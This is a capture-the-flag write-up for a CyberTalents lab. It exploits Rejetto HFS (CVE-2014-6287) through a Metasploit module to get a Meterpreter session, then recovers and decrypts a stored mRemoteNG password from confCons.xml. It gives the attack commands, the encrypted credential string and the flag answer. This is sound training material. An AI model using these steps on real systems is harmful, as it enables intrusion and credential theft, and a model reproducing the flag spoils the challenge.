# Remote

| Field | Details |
| :--- | :--- |
| **Platform** | CyberTalents |
| **Category** |  |
| **Difficulty** | Medium |

---

## Overview

The target Windows host runs Rejetto HTTP File Server (HFS) on port `1337` (`CVE-2014-6287`), allowing initial access, followed by recovering and decrypting an mRemoteNG password from `confCons.xml` (`CVE-2020-24307`).

---

## Reconnaissance & Approach

Since the hint called out port `1337`, I started by probing that port with Nmap to identify the exact service and version running on it. Once HFS came back with `CVE-2014-6287`, I went straight for remote code execution to get a foothold, then looked around the system for saved credentials—spotting mRemoteNG and its `confCons.xml` config file.

---

## Exploitation / Solution Steps

1. **Service scan on port 1337:** Ran Nmap against port `1337` with `-sV` for version detection and `-T5` for speed, which pointed to a vulnerable Rejetto HFS version tied to `CVE-2014-6287`:

   ```bash
   nmap <TARGET_IP> -p 1337 -T5 -sV
   ```

2. **Initial access via Metasploit:** Loaded `exploit/windows/http/rejetto_hfs_exec`, set `RHOSTS` and `RPORT` to `1337`, and ran the module to open a Meterpreter session:

   ```text
   use exploit/windows/http/rejetto_hfs_exec
   set RHOSTS <TARGET_IP>
   set RPORT 1337
   run
   ```

3. **Locate mRemoteNG files and stored password:** Found mRemoteNG under `C:\Program Files (x86)\mRemoteNG` and checked `C:\Users\<Username>\AppData\Roaming\mRemoteNG\confCons.xml` (`CVE-2020-24307`), pulling out the encrypted password string:

   ```text
   C:\Program Files (x86)\mRemoteNG
   C:\Users\<Username>\AppData\Roaming\mRemoteNG\confCons.xml
   ```

   ```text
   UrEP/swCis5pretwdL/frrCaV5c6P4mPz2RcKr91qJAj1yiMtMUg5zrbxH6gyqoMQZSs0HIbPn/K6mx3rkvjBXYaXw==
   ```

   *(Note: Replace `<Username>` with the actual user folder on the target.)*

4. **Decrypt the password:** Made `mremoteng_decrypt.py` executable and ran it with `-s` against the encrypted string:

   ```bash
   chmod +x mremoteng_decrypt.py
   ./mremoteng_decrypt.py -s 'UrEP/swCis5pretwdL/frrCaV5c6P4mPz2RcKr91qJAj1yiMtMUg5zrbxH6gyqoMQZSs0HIbPn/K6mx3rkvjBXYaXw=='
   ```


---

## Remediation / Key Takeaway

Keep exposed web/file services like Rejetto HFS patched against known RCE vulnerabilities (`CVE-2014-6287`), and avoid storing reusable credentials in weak or easily recoverable formats inside configuration files like `confCons.xml` (`CVE-2020-24307`).

---

## Flag

<details>
<summary>🚩 Reveal Flag</summary>

```text
aw3s0m3_r3m0te_fl4g
```

</details>
